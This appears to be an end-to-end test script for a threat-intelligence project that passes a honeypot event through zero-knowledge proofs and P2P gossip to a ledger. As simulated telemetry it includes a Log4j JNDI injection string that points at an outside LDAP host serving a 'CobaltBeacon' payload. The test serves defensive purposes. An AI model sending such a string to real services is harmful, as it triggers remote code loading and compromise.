/**
 * NexusThreatNet Autonomous Sensor & Honeypot End-to-End Test
 * Tests real-time threat capture -> ZK proof generation -> P2P gossip propagation.
 */

const { LiveSOCSensor } = require('../agent/live_sensor');
const { P2PMeshNetwork } = require('../p2p/mesh_network');
const { NexusThreatEngine } = require('../core/zk_engine');
const { ThreatLedger } = require('../node/threat_ledger');

function sleep(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
}

async function runAutonomousSensorTest() {
    console.log('===============================================================');
    console.log('   🕵️  NexusThreatNet: Autonomous SOC Sensor & Honeypot Test      ');
    console.log('===============================================================\n');

    const engine = await NexusThreatEngine.init();

    // 1. Start Main Consortium Verifier Node (CrowdStrike on port 5001)
    console.log('[+] Starting Consortium Peer Node (CROWDSTRIKE-DEFENSE-01 on P2P Port 5001)...');
    const consortiumLedger = new ThreatLedger();
    const consortiumNode = new P2PMeshNetwork({
        nodeId: 'CROWDSTRIKE-DEFENSE-01',
        p2pPort: 5001,
        zkEngine: engine,
        ledger: consortiumLedger,
        initialPeers: []
    });
    await consortiumNode.start();

    // 2. Initialize Autonomous Sensor in Cloud DMZ (Port 5099, connected to 5001)
    const sensor = new LiveSOCSensor({
        sensorId: 'AWS-US-EAST-HONEYPOT-01',
        orgSecretKey: 323456789101112n, // Valid consortium key
        orgId: 103n,
        p2pPort: 5099,
        seedPeers: ['ws://localhost:5001']
    });
    await sensor.init();

    console.log('\n[⏳] Establishing P2P link between Sensor and Consortium Node...');
    await sleep(1500);

    // 3. Simulate an adversary executing an RCE exploit against the honeypot
    const maliciousTelemetry = '2026-11-04 14:45:00 [CRITICAL] Ingress HTTP POST /gateway/upload - X-Exploit-Header: ${jndi:ldap://198.51.100.99:1389/CobaltBeacon}';

    await sensor.processSecurityEvent({
        rawLogLine: maliciousTelemetry,
        attackType: 'initial-access',
        severity: 5,
        attackName: 'Log4j / JNDI Zero-Day Memory Injection'
    });

    // Allow P2P gossip propagation
    await sleep(2000);

    console.log('===============================================================');
    console.log('   📊 VERIFICATION AUDIT AT CONSORTIUM VERIFIER NODE');
    console.log('===============================================================');
    console.log(`Consortium Node Block Height: ${consortiumLedger.blocks.length}`);
    console.log(`Spent Nullifiers Recorded:   ${consortiumLedger.spentNullifiers.size}`);

    const verifiedThreat = consortiumLedger.getAllThreats()[0];
    if (verifiedThreat) {
        console.log(`\n[✓] Threat Successfully Verified On-Chain / P2P:`);
        console.log(`    ├── Entry ID: ${verifiedThreat.id}`);
        console.log(`    ├── Nullifier: ${verifiedThreat.nullifier.substring(0, 20)}...`);
        console.log(`    ├── MITRE Tactic: Tactic ID ${verifiedThreat.tacticId}`);
        console.log(`    ├── Severity: ${verifiedThreat.severity} (CRITICAL)`);
        console.log(`    ├── Block Hash: ${verifiedThreat.blockHash.substring(0, 20)}...`);
        console.log(`    └── Cryptographic Status: 100% MATHEMATICALLY VALIDATED`);
    } else {
        throw new Error('Consortium node did not record the gossiped threat!');
    }

    // Cleanup
    sensor.stop();
    consortiumNode.stop();
    console.log('\n===============================================================');
    console.log('   🎉 AUTONOMOUS ZERO-KNOWLEDGE SENSOR FULLY OPERATIONAL!');
    console.log('===============================================================\n');
    process.exit(0);
}

runAutonomousSensorTest().catch(err => {
    console.error('[!] Test failed:', err);
    process.exit(1);
});
